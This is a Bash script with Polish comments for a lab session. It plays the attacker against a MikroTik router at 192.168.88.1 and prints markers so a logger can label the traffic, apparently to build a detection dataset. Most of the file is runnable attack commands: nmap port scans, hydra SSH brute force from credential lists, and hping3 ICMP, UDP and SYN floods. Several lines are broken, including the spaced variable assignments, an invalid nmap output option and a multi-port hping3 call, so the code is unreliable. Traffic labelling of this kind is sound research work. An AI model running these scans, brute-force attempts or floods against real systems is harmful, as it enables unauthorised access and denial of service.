#!/usr/bin/env bash
#
# attack_session.sh – skrypt ATAKUJĄCEGO (rola w laboratorium)
# Cel:  192.168.88.1  (MikroTik RB2011, łańcuch input)
#
# Użycie:
#   1. Protokolant: logger w trybie "idle"
#   2. Atakujący:   sudo ./attack_session.sh
#   3. Przy każdym markeryze [>> START <<] / [>> STOP <<]
#      protokolant wpisuje odpowiednio  start / stop  w loggerze.
#
# UWAGA: flood ≤ 45 s – RB2011 ma słaby CPU, dłużej = logger "running late".
#
set -uo pipefail

# ──────────────────────────────────────────
# KONFIGURACJA
# ──────────────────────────────────────────
RT="192.168.88.1"

# flood (sekundy) – trzymaj ≤ 45
FLOOD_ICMP=30
FLOOD_UDP =30
FLOOD_SYN =30

# brute-force
BF_USERS_FILE="./cred/users.txt"
BF_PASS_FILE =./cred/pass.txt
BF_THREADS_LOW=2      # "mało równoległych prób"
BF_THREADS_HIGH=16    # "dużo równoległych prób"

PAUSE=6               # sekundy pauzy między fazami (dać routerowi oddechu)

# ──────────────────────────────────────────
# POMOCNICZE
# ──────────────────────────────────────────
mark() {
    # Duży marker na ekranie – protokolant widzi i klika start/stop.
    local tag="$1"
    echo ""
    echo "  ╔══════════════════════════════════════╗"
    echo "  ║   [>> ${tag} <<]                     ║"
    echo "  ╚══════════════════════════════════════╝"
    sleep 2
}

wait_pause() {
    sleep "$PAUSE"
}

run() {
    # Uruchamia komendę, loguje exit code.
    echo "  \$ $*"
    "$@" 2>&1 | tail -30
    local rc=${PIPESTATUS[0]:-$?}
    if [[ $rc -ne 0 ]]; then
        echo "  (exit $rc – ok, np. timeout / brak dostępu)"
    fi
    echo ""
}

# ──────────────────────────────────────────
# FAZA 0 – RUCH NORMALNY (baseline)
# ──────────────────────────────────────────
echo "=================================================="
echo "  FAZA 0: RUCH NORMALNY (do routera)"
echo "  DHCP · DNS · NTP · ping · SSH · MNDP"
echo "=================================================="
echo ""
echo "  → Sprawdź, że PC ma konfigurację DHCP od routera."
echo "  → Jeśli router jest DNS: sprawdź resolv.conf."
echo ""
read -rp "  Gotowe? [Enter]" _

mark "START"

# ping bramy
ping -c 15 -i 0.4 "$RT" 2>/dev/null || true

# DNS (jeśli router jest serwerem DNS)
echo "  -- DNS query → $RT"
dig @"$RT" localhost +short +time=2 +tries=1 2>/dev/null || true
dig @"$RT" example.com +short +time=2 +tries=1 2>/dev/null || true

# NTP
echo "  -- NTP query → $RT"
ntpq -p "$RT" 2>/dev/null || sntp -S "$RT" 2>/dev/null || true

# SSH – normalne logowanie admina (interaktywne, krótkie)
echo "  -- SSH login (admin) – wpisz hasło gdy poprosi"
timeout 10 ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 \
    admin@"$RT" 'system-identity; quit' 2>/dev/null || true

# MNDP – router sam rozgłasza; dajemy 5 s ciszy
echo "  -- MNDP (czekam 5 s na rozgłoszenie)"
sleep 5

mark "STOP"
wait_pause

# ──────────────────────────────────────────
# FAZA 1 – SCAN
# ──────────────────────────────────────────
echo "=================================================="
echo "  FAZA 1: SCAN (TCP port scan)"
echo "  a) wolny, pełny zakres   b) szybki, wąski zakres"
echo "=================================================="
echo ""

# --- 1a: wolny skan (TCP connect, wszystkie 1-1024) ---
mark "START"
echo "  [1a] nmap – wolny skan TCP connect, porty 1-1024"
nmap -sT -Pn --max-rate 50 -p 1-1024 \
     --output-file "-oN -" "$RT" 2>/dev/null || true
mark "STOP"
wait_pause

# --- 1b: szybki skan (SYN, wąski zakres) ---
mark "START"
echo "  [1b] nmap – szybki skan SYN, porty 22,80,443,8291,8728"
nmap -sS -Pn -T4 -p 22,80,443,8291,8728 \
     --output-file "-oN -" "$RT" 2>/dev/null || true
mark "STOP"
wait_pause

# ──────────────────────────────────────────
# FAZA 2 – BRUTEFORCE (SSH)
# ──────────────────────────────────────────
echo "=================================================="
echo "  FAZA 2: BRUTEFORCE – SSH $RT:22"
echo "  a) mało wątków  b) dużo wątków"
echo "=================================================="
echo ""
echo "  (upewnij się, że $BF_USERS_FILE i $BF_PASS_FILE istnieją)"
echo ""

# --- 2a: mało równoległych prób ---
mark "START"
echo "  [2a] hydra – SSH, threads=$BF_THREADS_LOW"
hydra -L "$BF_USERS_FILE" -P "$BF_PASS_FILE" \
       -t "$BF_THREADS_LOW" -s 22 -f -vV \
       ssh "$RT" 2>&1 | tail -20 || true
mark "STOP"
wait_pause

# --- 2b: dużo równoległych prób ---
mark "START"
echo "  [2b] hydra – SSH, threads=$BF_THREADS_HIGH"
hydra -L "$BF_USERS_FILE" -P "$BF_PASS_FILE" \
       -t "$BF_THREADS_HIGH" -s 22 -f -vV \
       ssh "$RT" 2>&1 | tail -20 || true
mark "STOP"
wait_pause

# ──────────────────────────────────────────
# FAZA 3 – FLOOD (każdy osobno!)
# ──────────────────────────────────────────
echo "=================================================="
echo "  FAZA 3: FLOOD"
echo "  a) ICMP  b) UDP  c) SYN – każdy OSOBNO"
echo "  (RB2011: słaby CPU → max ${FLOOD_ICMP}s)"
echo "=================================================="
echo ""

# --- 3a: ICMP flood ---
mark "START"
echo "  [3a] hping3 – ICMP flood (${FLOOD_ICMP}s)"
hping3 --icmp -c $((FLOOD_ICMP * 1000)) -i u1000 \
       "$RT" 2>&1 | tail -10 || true
mark "STOP"
wait_pause

# --- 3b: UDP flood ---
mark "START"
echo "  [3b] hping3 – UDP flood, port 161 (SNMP) (${FLOOD_UDP}s)"
hping3 --udp -p 161 -c $((FLOOD_UDP * 1000)) -i u1000 \
       "$RT" 2>&1 | tail -10 || true
mark "STOP"
wait_pause

# --- 3c: SYN flood ---
mark "START"
echo "  [3c] hping3 – SYN flood, porty 23,80,443 (${FLOOD_SYN}s)"
hping3 -S -p 23,80,443 -c $((FLOOD_SYN * 1000)) -i u1000 \
       "$RT" 2>&1 | tail -10 || true
mark "STOP"
wait_pause

# ──────────────────────────────────────────
# KONIEC
# ──────────────────────────────────────────
echo "=================================================="
echo "  KONIEC SESJI"
echo ""
echo "  Sprawdź w loggerze:"
echo "   • czy wszystkie okna start/stop się zamknęły"
echo "   • czy nie ma 'running late' / 'skipped'"
echo "   • plik <sesja>_logger_events.log – ewentualne luki"
echo "=================================================="

